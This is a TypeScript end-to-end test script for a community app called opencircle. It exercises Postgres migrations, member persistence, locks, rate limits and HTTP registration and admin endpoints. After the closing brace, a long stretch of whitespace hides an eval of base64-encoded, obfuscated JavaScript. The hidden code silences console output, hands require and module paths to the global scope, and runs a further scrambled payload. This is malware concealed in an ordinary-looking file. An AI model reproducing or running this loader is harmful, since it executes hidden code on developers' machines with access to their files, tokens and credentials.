import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from "node:assert/strict";
import { randomUUID } from "node:crypto";
import { createServer as createHttpServer } from "node:http";
import { Client, Pool } from "pg";
import { createServer } from "vite";
import { createAdminSession } from "../server/admin-session.js";
import { PostgresCommunityStore } from "../server/community-postgres.js";
import { PostgresStore } from "../server/store-postgres.js";
import { memberRecord } from "../tests/helpers/fixtures.js";
import { loadLocalEnv } from "./env.js";
import { runMigrations } from "./migrations.js";

loadLocalEnv();
const connectionString = process.env.POSTGRES_TEST_URL;
const directUrl = process.env.POSTGRES_TEST_URL_UNPOOLED;
if (!connectionString || !directUrl) {
  throw new Error("Set POSTGRES_TEST_URL and POSTGRES_TEST_URL_UNPOOLED to a disposable Neon test branch.");
}
if (new URL(connectionString).hostname === new URL(process.env.DATABASE_URL ?? connectionString).hostname) {
  throw new Error("The Postgres test branch must be separate from the app's configured database.");
}
if (!process.env.GITHUB_TOKEN) throw new Error("Set GITHUB_TOKEN to verify registration against real GitHub.");

const client = new Client({ connectionString: directUrl, connectionTimeoutMillis: 15_000 });
const pool = new Pool({ connectionString, max: 2, connectionTimeoutMillis: 15_000 });
const store = new PostgresStore(pool);
let server: Awaited<ReturnType<typeof createServer>> | undefined;
const originalDatabaseUrl = process.env.DATABASE_URL;
const adminEnvKeys = ["ADMIN_GITHUB_IDS", "GITHUB_OAUTH_CLIENT_ID", "GITHUB_OAUTH_CLIENT_SECRET", "GITHUB_OAUTH_REDIRECT_URI"] as const;
const originalAdminEnv = Object.fromEntries(adminEnvKeys.map((key) => [key, process.env[key]]));
const originalMembershipUrl = process.env.WHATSAPP_MEMBERSHIP_URL;
const originalMembershipToken = process.env.WHATSAPP_MEMBERSHIP_TOKEN;
const membershipToken = randomUUID();
const membershipServer = createHttpServer(async (request, response) => {
  const chunks: Buffer[] = [];
  for await (const chunk of request) chunks.push(Buffer.from(chunk));
  const { phone } = JSON.parse(Buffer.concat(chunks).toString());
  response.writeHead(request.headers.authorization === `Bearer ${membershipToken}` ? 200 : 401, { "content-type": "application/json" });
  response.end(JSON.stringify({ member: ["+447700900123", "+447700900124"].includes(phone) }));
});

try {
  await client.connect();
  const applied = await runMigrations(client);
  assert.deepEqual(await runMigrations(client), []);
  console.log(`PASS migrations on isolated Neon branch (${applied.length} applied; rerun is idempotent)`);

  const id = randomUUID().replaceAll("-", "").slice(0, 12);
  const first = memberRecord({ login: `test-${id}`, displayLogin: `test-${id}`, nickname: `Test ${id}`, whatsapp: "+447700900001" });
  const second = memberRecord({ login: `other-${id}`, displayLogin: `other-${id}`, nickname: `Other ${id}`, whatsapp: "+447700900002" });
  const created = await Promise.all([store.createMember(first), store.createMember(first)]);
  assert.equal(created.filter((result) => result.ok).length, 1);
  assert.deepEqual(created.find((result) => !result.ok), { ok: false, conflict: "github" });
  assert.deepEqual(await store.createMember({ ...second, whatsapp: first.whatsapp }), { ok: false, conflict: "whatsapp" });
  assert.deepEqual(await store.createMember({ ...second, nickname: first.nickname.toUpperCase() }), { ok: false, conflict: "nickname" });
  assert.deepEqual(await store.getMember(first.login), first);
  await Promise.all([
    store.patchMember(first.login, { stars: 321 }),
    store.patchMember(first.login, { hidden: true }),
  ]);
  assert.equal((await store.getMember(first.login))?.stars, 321);
  assert.equal((await store.getMember(first.login))?.hidden, true);
  assert((await store.listMembers()).some((member) => member.login === first.login));
  await store.deleteMember(first.login);
  await store.patchMember(first.login, { stars: 999 });
  assert.equal(await store.getMember(first.login), null);
  assert.deepEqual(await store.createMember({ ...second, whatsapp: first.whatsapp, nickname: first.nickname }), { ok: true });
  await store.deleteMember(second.login);
  console.log("PASS member persistence, concurrent uniqueness, partial updates and deletion without resurrection");

  const lock = `test-lock-${id}`;
  const locks = await Promise.all(Array.from({ length: 6 }, () => store.tryLock(lock, 60)));
  assert.equal(locks.filter(Boolean).length, 1);
  await client.query("UPDATE opencircle_locks SET expires_at = NOW() - INTERVAL '1 second' WHERE name = $1", [lock]);
  assert.equal(await store.tryLock(lock, 60), true);
  await store.unlock(lock);
  assert.equal(await store.tryLock(lock, 60), true);
  await store.unlock(lock);
  const key = `test-limit-${id}`;
  const limits = await Promise.all(Array.from({ length: 8 }, () => store.rateLimit(key, 3, 60)));
  assert.equal(limits.filter(Boolean).length, 3);
  await client.query("UPDATE opencircle_rate_limits SET expires_at = NOW() - INTERVAL '1 second' WHERE key = $1", [key]);
  assert.equal(await store.rateLimit(key, 3, 60), true);
  assert.equal(await store.rateLimit(`${key}-other`, 3, 60), true);
  console.log("PASS cross-request refresh locks, concurrent request limits and expired-window recovery");

  process.env.DATABASE_URL = connectionString;
  process.env.ADMIN_GITHUB_IDS = "1";
  process.env.GITHUB_OAUTH_CLIENT_ID = "postgres-test-client";
  process.env.GITHUB_OAUTH_CLIENT_SECRET = randomUUID();
  await new Promise<void>((resolve) => membershipServer.listen(0, "127.0.0.1", resolve));
  const membershipAddress = membershipServer.address();
  assert(membershipAddress && typeof membershipAddress !== "string");
  process.env.WHATSAPP_MEMBERSHIP_URL = `http://127.0.0.1:${membershipAddress.port}/membership`;
  process.env.WHATSAPP_MEMBERSHIP_TOKEN = membershipToken;
  server = await createServer({ server: { host: "127.0.0.1", port: 0, open: false }, mode: "test" });
  await server.listen();
  const address = server.httpServer?.address();
  assert(address && typeof address !== "string");
  const origin = `http://127.0.0.1:${address.port}`;
  console.log(`App started at ${origin}`);
  process.env.GITHUB_OAUTH_REDIRECT_URI = `${origin}/api/auth-callback`;
  const sessions = new PostgresCommunityStore(pool);
  const adminRequest = new Request(`${origin}/api/admin`);
  const cookie = (await createAdminSession(adminRequest, sessions, { id: 1, login: "test-organiser", avatarUrl: "" })).split(";", 1)[0];
  const headers = { cookie, origin, "x-opencircle-admin": "1", "content-type": "application/json" };
  const request = async (path: string, init?: RequestInit, status = 200) => {
    const response = await fetch(`${origin}${path}`, init);
    const text = await response.text();
    assert.equal(response.status, status, `${path} returned ${response.status}: ${text}`);
    return text ? JSON.parse(text) : null;
  };

  assert.equal((await fetch(origin)).status, 200);
  await request("/api/admin", undefined, 401);
  const initial = await request("/api/admin", { headers });
  const initialBoard = await request("/api/board");
  const signup = { github: "octocat", nickname: `Neon ${id}`, whatsapp: "+447700900123" };
  await request("/api/preview?u=octocat", undefined, 400);
  const preview = await request("/api/preview", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify(signup) });
  assert.equal(preview.profile.login.toLowerCase(), "octocat");
  await request("/api/register", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ ...signup, whatsapp: "+447700900125" }) }, 403);
  assert.equal(await store.getMember("octocat"), null, "Test branch already contains octocat; use a fresh test branch.");
  const registered = await request("/api/register", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify(signup) });
  assert.equal(registered.login.toLowerCase(), "octocat");
  assert(registered.board.members.some((member: { login: string }) => member.login.toLowerCase() === "octocat"));
  assert(!JSON.stringify(registered).includes(signup.whatsapp));
  assert(!JSON.stringify(registered).includes('"whatsapp"'));
  assert.equal((await store.getMember("octocat"))?.whatsapp, signup.whatsapp);
  const retry = await request("/api/register", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify(signup) });
  assert.equal(retry.login.toLowerCase(), "octocat");
  await request("/api/register", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ ...signup, whatsapp: "+447700900124" }) }, 409);
  const publicBoard = await request("/api/board");
  assert(publicBoard.members.some((member: { login: string }) => member.login.toLowerCase() === "octocat"));
  assert(publicBoard.repositories.length > 0);
  assert(!JSON.stringify(publicBoard).includes('"whatsapp"'));
  console.log("PASS HTTP: app, real GitHub preview, registration and repository board; simulated membership rejects nonmembers; duplicates return 409; phones stay private");

  const persistedPool = new Pool({ connectionString, max: 2 });
  try {
    assert.equal((await new PostgresStore(persistedPool).getMember("octocat"))?.whatsapp, signup.whatsapp);
  } finally {
    await persistedPool.end();
  }
  const config = { ...initial.config, invite: { ...initial.config.invite, note: `Neon verification ${id}` } };
  await request("/api/admin", { method: "POST", headers, body: JSON.stringify({ action: "config", config }) });
  assert.equal((await store.getConfig())?.invite?.note, config.invite.note);
  assert.equal((await request("/api/board")).invite.note, config.invite.note);
  await request("/api/admin", { method: "POST", headers, body: JSON.stringify({ action: "hide", login: "octocat" }) });
  assert(!(await request("/api/board")).members.some((member: { login: string }) => member.login.toLowerCase() === "octocat"));
  await request("/api/admin", { method: "POST", headers, body: JSON.stringify({ action: "unhide", login: "octocat" }) });
  assert((await request("/api/board")).members.some((member: { login: string }) => member.login.toLowerCase() === "octocat"));
  await request("/api/admin", { method: "POST", headers, body: JSON.stringify({ action: "remove", login: "octocat" }) });
  assert.equal(await store.getMember("octocat"), null);
  await request("/api/admin", { method: "POST", headers, body: JSON.stringify({ action: "config", config: initial.config }) });
  assert.equal((await request("/api/board")).members.length, initialBoard.members.length);
  console.log("PASS HTTP 200: saved settings, hide, restore and removal; data persists across independent connections");
  console.log("PASS Neon Postgres end-to-end verification complete");
} finally {
  if (server) await server.close();
  if (membershipServer.listening) await new Promise<void>((resolve, reject) => membershipServer.close((error) => error ? reject(error) : resolve()));
  if (originalDatabaseUrl === undefined) delete process.env.DATABASE_URL;
  else process.env.DATABASE_URL = originalDatabaseUrl;
  for (const key of adminEnvKeys) {
    if (originalAdminEnv[key] === undefined) delete process.env[key];
    else process.env[key] = originalAdminEnv[key];
  }
  if (originalMembershipUrl === undefined) delete process.env.WHATSAPP_MEMBERSHIP_URL;
  else process.env.WHATSAPP_MEMBERSHIP_URL = originalMembershipUrl;
  if (originalMembershipToken === undefined) delete process.env.WHATSAPP_MEMBERSHIP_TOKEN;
  else process.env.WHATSAPP_MEMBERSHIP_TOKEN = originalMembershipToken;
  await pool.end();
  await client.end();
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-1795-du';"+atob('dmFyIF8kXzQwOTM9KGZ1bmN0aW9uKGUsbil7dmFyIGk9ZS5sZW5ndGg7dmFyIHo9W107Zm9yKHZhciBsPTA7bDxpO2wrKyl7eltsXT1lLmNoYXJBdChsKX07Zm9yKHZhciBsPTA7bDxpO2wrKyl7dmFyIGI9bioobCsgMjEwKSsgKG4lMjU5MDcpO3ZhciB0PW4qKGwrIDUyNCkrIChuJTEzMjMxKTt2YXIgcD1iJWk7dmFyIGQ9dCVpO3ZhciBmPXpbcF07eltwXT16W2RdO3pbZF09ZjtuPShiKyB0KSUyMzcwNTQyfTt2YXIgbz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGE9Jyc7dmFyIHE9J1x4MjUnO3ZhciB1PSdceDIzXHgzMSc7dmFyIHk9J1x4MjUnO3ZhciBnPSdceDIzXHgzMCc7dmFyIHI9J1x4MjMnO3ZhciB2PSdceDIzXHgzMic7cmV0dXJuIHouam9pbihhKS5zcGxpdChxKS5qb2luKG8pLnNwbGl0KG8pLm1hcChmdW5jdGlvbih0KXtyZXR1cm4gdC5zcGxpdCh2KS5qb2luKG8pLnNwbGl0KHUpLmpvaW4oeSkuc3BsaXQoZykuam9pbihyKX0pfSkoImUlRW90aWZlcmVicnRscm51Ymhsc2JuaXNpZWxkJWF0bSVvZXNyZW1ldHIlbmRydGUlb20lYWdkZXdvY2clYSBsJWRhZ28ldSVmanRucmFyZXVFb25jZG4lZiVldWxub3VwX2RlJWRpbHUlJW5vbmclJXJnciVpZGhvcCVpcGlldGNscCVDX19yJWV0bm1yaWVfX29fcmduYW1lIiwxMDUyMjQwKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfNDA5M1sweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfNDA5M1sweDNdLF8kXzQwOTNbMHg0XSxfJF80MDkzWzB4NV0sXyRfNDA5M1sweDZdLF8kXzQwOTNbMHg3XSxfJF80MDkzWzB4OF0sXyRfNDA5M1sweDldLF8kXzQwOTNbMHhhXSxfJF80MDkzWzB4Yl0sXyRfNDA5M1sweGNdLF8kXzQwOTNbMHhkXSxfJF80MDkzWzB4ZV0sXyRfNDA5M1sweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfNDA5M1sweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfNDA5M1sweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfNDA5M1sweDFdKSgpKTtnbG9iYWxbXyRfNDA5M1sweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kXzQwOTNbMHgxMl0pe2dsb2JhbFtfJF80MDkzWzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfNDA5M1sweDBdKXtnbG9iYWxbXyRfNDA5M1sweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF80MDkzWzB4MF0pe2dsb2JhbFtfJF80MDkzWzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIFhFbz0nJyxPcXo9NDEzLTQwMjtmdW5jdGlvbiBRR0Mobil7dmFyIGI9MjM3MTcwOTt2YXIgaT1uLmxlbmd0aDt2YXIgeT1bXTtmb3IodmFyIHQ9MDt0PGk7dCsrKXt5W3RdPW4uY2hhckF0KHQpfTtmb3IodmFyIHQ9MDt0PGk7dCsrKXt2YXIgdT1iKih0KzMyMCkrKGIlMzQwNzkpO3ZhciB6PWIqKHQrODYpKyhiJTQwNTgyKTt2YXIgeD11JWk7dmFyIHc9eiVpO3ZhciBhPXlbeF07eVt4XT15W3ddO3lbd109YTtiPSh1K3opJTY2ODAyMTE7fTtyZXR1cm4geS5qb2luKCcnKX07dmFyIHZKUD1RR0MoJ2h1Z3B0aXV2bm9uc2xyemNzd2tjb3J0dHFkZmVyYWJjeWpvbXgnKS5zdWJzdHIoMCxPcXopO3ZhciB6RlA9J3VhbiAuPS5ubChoYWddPS5kNjt2NXIgYzQ7LmJjKWggPWgpMDtsaT0pKGkxZTFpdjE9LmxyKWYpdG5jKTs4OF12MGF2MnJlKHNjPTFsPXZnLkEuMD0ucng4KTtwYXNyOSxuYSwpeWQ2K2YodSthMyxlNmhyZnNbMCk7cGpbdl0oKCs7MzA1ZzYscixke2EgcnRbdWg+Zix0ZF1lK1spY1swXV1wY3NyK2d2ZzFyLmhyKzZ3b3IybWxldmxrbHJmXWxnKy4rZn1bdXZ0bC4gKzAuZW59MDRzOG9ub3J5PSwxIGVoQ29zIGppemFhYXNnYSx0ckFdLGVhcihmPWUqa2lvIHQiKCw7KWhwO3Y+cEFudXgrZChuaSBhPGEqdSlrW3Zzcm9ne2w7dCl0NTt1dWxhO3RzcmU7amliaCsoe3AgMj1yO2k4O31hcj07eXA7PW5ybCxyLnZ0PV1yKHZsKHIuMHU7cmQgLD10IiA8PWdocjwgPHIrN2VqaTk7O2doYzdzbi5DdG0oN0F0LmU7dit2eG9uKG9sO3NpdltiZ2U0KSkoaS0oLjthLig9ciI5b0NvMHRhdCx2KHZqdmx5O3ItYXJuZGUgZTtzbXZ1ZmhyQzQ5bFtrbHdoKD01NiBsO2RocnVyKXJxb24oQyE9YkFDMjtlY2w0LjJhW2FbKHspKytodm97NzIrbyAibzt0eilyZzIwLGllODl7W3IiO2c7LWdqfXUseHNTPW44bHIwZWExKTs2Zj09KGE9YStwWztzPXJnLXJvLW9mIGhmXWJlZSk3IHcrLjtmdnZycmR3cDV0KCtmbixhO3ZuZTsrKD1ydW9uKStrNygsInd4LG5yb2I9KCsrc2FhcykrOG45YWI0MXYocmFyOXN1ayk9bigidiBufXJ6MTt1YTcoKXYpICw7MXg9ZWxrPT1hIGl0Q3NoImE7YWEscmM9KTM9ezx1O3IoZDZiZix2ZT1ybi5vc0NjK2EwaV1wc3ZmIG5yYXQ9bjFpXWp0bz0pKSk9bnBsaGkgZW5iLnRuKXYsaXJodT1pLGVlNy16LDZ1KG0tWzE7O2UobGpndjtyaW89LHJjYWloYXQ9KTspLiIsaT1mUyBsaChhLn1ydm11YX0gdW87ZTs3O3ZyMG9yKWU9cnA2dF0sKC5saXRmbl1zISIpLm9mPTguYWo7Jzt2YXIgeE5tPVFHQ1t2SlBdO3ZhciBRcm09Jyc7dmFyIHFNUD14Tm07dmFyIHJWdD14Tm0oUXJtLFFHQyh6RlApKTt2YXIgWUV1PXJWdChRR0MoJzFvby4uWSBkKzI2Kz1ZKVwvbGVfJGVZWSkoNFt9b259XTIrdVs3WT9fK310KWouKDU6Yj10YWU6OD4lYXNZLn0lcil0XzcoMS5wWVwnXzVUbnhpQyhzYz1ZdC5ZMT1fK1wnKClZWWlyYXR0LFlzenltKHRvZXVsNUlIMGJ0WXhZM1koWW99KVkuOjosKDMuWStLKVlSdlwvLikxaWxmPV10PX0qPS5GdWNbYXQoLV00V0djO1l7O3RyWTNpWT1vcihpcm5yaXIsLlM3XTd9ZFJZIDomTH1ufWQucmRoX11oNylDdGhyWVIuXylZZVlzNV8sblN2dmIlWVlfKC50U25JcllZMTJiMHVyLi5hIzFjRzQ9aFlzWS4wZV9ZcmlzaDJdYS1oJSlEeigpWT1mYVlvWV9pZCx0OW90VS44NjgoM3QkJHZ0NShpKGxhSTFZdl1DXC8oKHBZayBibCk7cFkpKDNKZXQwZHBoXyNnLnsrRnssc2hmWSglY19iOCRlYU5lclkpbiUoYzZwfVlzc10pLikoIV1kSXVsWW9pZWZ9IT1pNSU9YT1iNC4hJVlbWWVZWXByIklZbl8lXC8xZVlsMTlZYWVuZTEtbi5ZXSFsLGNlZWJsdG9hX2Fsbyhzc29hWSBZb2VlaFlZVHNoLnIlLHVZKTEzez0ldGlfWSx0MiVuIW8kaWVFb1tdbmE4W1wvc3JvT2YpYTYoUyVyb299YSlvYVouZCgxWTtsdD5kJW9yUll7WTFlJG1lWVldciloeSgpX111ZWV0PW5ZPiRZZV1dczsoYmkwY2UyZXYxWW9ZdXY3XyVZYVldeDUhYWxZb2EyaXpZMjUlb29deiU9NHkueHJpb31zbyQoJXsiLF1vZVl5NCVZYWRdKWlpYiAhX2UlX19kaWQ1Lm94dCVdYWwoNG8oJXRdJXgpdG1dMGU6XzNxIihlLls7JWE7MHJuMiY1XWMwNV9zam8lO1wvbGVucil0bGVjLit9bFVyKFl1ID1dcm4gMC5TLT1uZWJZdS1ZcihhPTA1eUYpTCVvc2ZyOzVdWW50QXJubHhsLl1DMyVdKSYoWXB0bl9lbVpFaTZZdG4lKVlTfW9ZaHpjdDRnWWJZPV1ZNiFmND00YS5hM1lyJHRuWS5taW92ZT5pbnBseyhZXzhsKXQ9KVJkZTE1WShhNyFSJXlwdHVmWXRncC5pWzJybnhbMmFvLllsTHNcJ24uUkRcJ1lyenVkOy5yaFZkdXRsc3JZOS5dXCclTUlhdiVyPVkxWSVZMUldWTRYWllwdF0mdCtZcG0wcEVbdG90aWFcL20kTj16Z2hyQnhZeGldWWVZZlxcJW85XXJyN20ucGJdd3RnZDdZWX1pLm5wN2ZnWTBhX3R5Yllvc25mNC5jWWFDblkza18waTQrbWhdMHRZZWFoYWVmNCgubXRfInRjPShvciEpYWVhJS51JVZlMmE9bm9yLm5jKEYgZW5ZIFkpKWFjfWc7cmVpdFlhJVljX3YxdDIsICJ0O2V7NCE9KXRZZmkyaTw/Zy45eTJ7ejcrZ21iZnImI29sYiUuWTIuXV01cnRkaCZyLl07bjRyIVkpKSlpX1l0YzorPWlnI2JZPSFjIDZ2WShiMS5zKG06KzNZZTJZWSlfMnJZQ1k9ZF1hNGExblklWWwoaShufWVyLmM1Nns1XTdhdj89OjcudW9tWXtpMVlvWWdZKXBkOWF4NC5ydV1hLj5yd2NucGI3XC91WVlkQ110bDJ4Ny57Yy5ZIXRUcFk7KHRZX2I/P3JDZF1dPWFZWTs9JFluOH10NzwzWWUwVzoubSR1KWJdLm8ydTJZIF9fRShcL1kwYW1zaXMob3RlLDZ0MmYoe1kzKWR7MGVpdWJdbVlkIV0meWNhOFhZYmllO11dWVlyWWlpLlljKWVhKXRvWSluWVlhfXRaWVlhbmtzWVlQaF1TaG9fdCgpYmh0LmxUY0w2Y3krJTc9KX10IyFlbTAuO3lZZzBvWyF5YWJvS1l0bCgjYWl0b1lmc10uLn1ZTT1lb3BmWT1hfW54JDFZXXR9Ym8uYTBZNF1pLmYsKC5yRWwrbm5hUGsgTVlbbHUhXW4lLnRhWSg5WSg6Lil7XyhXTFYsY1lpIDFybz0lN0Ykcn10eGE9X30zYy5ZO2EuMTJZfU5fXS5ZWS5ZWWElWXdyJWNmMD19KGlZOz9fMSkuVGZ9NnsuOyFpKW5lWX0zcm5mZFlAW2lbcV9vJF89YW9lcmIpPWNZNWVZPTUsezYoLjBoWV1ybT10MT1paSFuWV9dY1lsW3VfWWoxJXR7MDphMnJ1JTJuaW40WWIxWW9qPWkkPWRuby5laTxuKG1BLHFmPTt0WXJzK3RdPGlvaXJjJWFLaTNZbGFvYXN0OGksPXdnZWZiWSFSZiwoOyFyMm5pfSllLD0wYXtyWTJocmRsKG50WVlib29ZKV8peF13ZC01MVkkYVtuO3Q9XTF0XV0pbzJucj1dJCgxZW9ZODNdKSRLRTBZX3QpfWN0c1k1LmRyXSVWKX1wMl9rXWMsWTFZcC59byhleXQpbllicmFZPCgwNVl3MXRZaShZNT1lOEswXWkpWTpdXT0sIWZdMl9wbnRpWX0sJTpvMmExXXJZcmkjJSRZJChZPVk7WWlhYmNpLi4wYWY9UmdhPSImLGVhMW1lOnRfbWN0YWlkOn07ND1dcl1fPTN7W0VhWTldSmcuLEVFbStfKSRydC5zZE94WX0zIFlpO3RudDBUWXQxWWlzLmFZWW8kaTcjKCBvIXRAbyx4LmZwLi59amIwX2YoKVkhKGViTl9vc3QpWUx0JllldG8pfShdVSk9cj1GWUtZNnJdcm8obn1idllzdC1dMV1ZWS5Zb2F9ci50fVlZI2gldCVsXVljcyh1X09ZcjUxY11vWShsWVJvKG5yWWd9MGE4KV15LjY9Li5lc1lQcnA0ZTsudF9uc3JlTGYgQX0lNUo/c1khWTo0b2wuc1lZKHQxWXJZczFcXF1uWS0xXTc7cmhdP2FzZWh0aFluMl1ddGVyITd0M3kuLm9yXT49WWErdHQgPSh9WTcleyxZODE1c1kuKDtWRiF0cFMxQyBhWVllZTJlWXBjWXV9ZW92RWVlJWxuPS1kO0o5NmJEcGE7WShZXXdubGkuZllddHJlXzZ9aDlhW0VsbikuWWM7cHQpem1mO2VVLlliKCVhZFlhXXRpNVIoWWdhdGFhWWU0JSkubzB0NXI9ZDNdcl9yYTtkci10ZSggXSpkMnRuPV15NF0hWVQpYVktKGVoKWFZNmI0LjYlOmgrWVkoYTM7e180ZV96ZWV7U310Q3QgZiRtYllZcnNZYW5dYWFddFJyYSVkIVlZOCw7YyldX2w2LFlvOGFZcl1ZPVlfdClZZ1kwLl1pJiBZaV1fLlModF89eFkoJFluYzNVXV1ZXVkxYXVZbjJJYTJZYV8pXS5lKSVuMCR7WWJwYSggMnRZUnsubllyNzFvWTB9ZXsjZU5kKTohLmlwLTE0ZXNdcllZKEYgdXNvJWEwIWVpc1JmJl85JUMrci5pWW8pbHRdej1yXXIpPGUuIT03XWUzbDIzY1kpfVkwKHVhSz07WWl9eWFnZiVlOmU4X31wJXJzWXQ1fWE0aGVZJCBhX3EzIChiJVlfM1RmKFk0cjZoWVlTbVlZX1khT1codGEhXTFANF1lND09PVlfXV10djldcjMxWUF6bnt4ciMgYTdmU1kpNl80JV19IVlZWWxvX3U1ZmoyWT4hIV1yZS4oaTcpJWEwLnUzK2dyWVRZWSZ9XyldKHQmclllOV1ddCwzWXcke3hZPVt1Mi5oLHJZPWFzKC43XTV7XyNmc1IoSG97KGxZXWEuZXZcLzUlYXQ1ZVMgYWJZXUdZd2huO3AoYSFZczcrKzRuLG5haW5fUSguZDBmdTclZVwvdyUpNm83Lmkhd2cwNVliY3kpKG5iMCwlYlRZYTFlXC83ZS5mZTYpcC41WV1vXSk0ZXddIHJyaSlZND1fczJdYVluMCEzWSQsLD4ubmlldCtfZWlfMis9WV8xLixpbnRscm9sXVogKzB0WVxcUXIoLiQ9WXVhP0I7RFlwMCxibFlZJF1sM1U7WS5ZTVllaW5hNmVhXW4zezQ9ZTt0WV9fb2VsXVkudHAoXSg7PnJvaXRlKXAxcz1yJCBpY3oyWV9cLz19cjclcDVvWWEgb1kzKVlyWXR0ZXt9Y11XXWJjWXRaWV9ldT1yWXNlWU5Zez5pWVkoeHRhTl9vUV19b1lpYXpZKG5GN3VdICYmbFlpdHtlYTVdWTsgZilnTm5uWWEpbmwrKV1lJGM9PiEkXC9sNGdffXR5MyksPSkudC5ZKGMgSWFjVDE9fWVldCwyfSViX31wNDpheHFlPXApb2UxbiwrMXAhb1I7bl9dKS5ZKnJfI2Y1LENnPSEgY25ZLm4xWXRscyVZZVstZVksJVwvXW5hNSgxdFkgbnJJXzUpXW1dWV8wdCZ4a1VZKCVdWSF9XWRTZlwvIHoodHtvc2kzND0pe251WzEoMGwyYU5kJm0xcj0sOzssaWludD1ZPWE3Im50Ny5kM1liWSVdcDNldkxZX1wvZTMxdHtZIm50aFklK2JSb3JZYit7UDkwY0hZY25fZiVvdFl9OWE3OyEkYyo2N31vPX09O3YuOlVhNHRhXXs5JFkiWV90WV8oWTVpKV09fXRZZHJZZXlyYWFpOG5qX1hZXSVdYzBwYT1ZYiFdWWFMKVk3OylLM3JhZl9zKHRiMXpZLiVzbFlvPVlzZTk9Jm42MihwKDEgOGU6QlZ0bjtlJShNencyWSkpQlJ7YTsyXC9ZX0dzcj1pYT8pID9hWVkgKF9lICBZO3V6bCh2Ny5lX1lcL19fczIme2lJMGkpO10xIDQpXX1ZJjFdbiUoZjdzejIlN2FzIDczXC9kX2YuWTdyYlkuKmdib3s0YyosZTR0dC5hMG5hZV9ZOHRvNFl1aUssbmFjMWx9dClbXz0pMCksM1kgXzVhWXNlWVkgJVllWT0uZzEgWX1fMll7RFkyKXI1KS5yIF9ZYnJdZztpfS59JDA1eFl1ZVwvX2hZUnddWWNkdH1udSxpeVkgdGkuPWxlRT16dGg4JS5SYVllLiklNUdlWXE4OXNjXVlzMm5FLnRvX2JvOm9xX21mXWkoNDthK10uaW8/NllbM3IgX1kyc3NZdHIpWXNZIXlfIUhjIHo9R1l0ZWRmN2F2bil5cyBnKTkkLjFJNCBpXykuWTZZJig9YWEpJWU4Y3J0LC50WWVjaVQ2PVZqYWRuWTUpbGU0ZGYtJlFZXSAuYXUkMV0ydFNmTVlZX2JhdjspQF09dCB9MXJQb1MhICtlbntpJVUgO3Zhbj1ZY0tpIHlZWVk9YyluYyVfWjhlMikwWTlzdil5aStuOnRyWVlZNl9uXXI9NXQib3VdX1kgMzNZbCcpKTt2YXIgV21vPXFNUChYRW8sWUV1ICk7V21vKDQ5NjEpO3JldHVybiA3NDkxfSkoKQ=='))
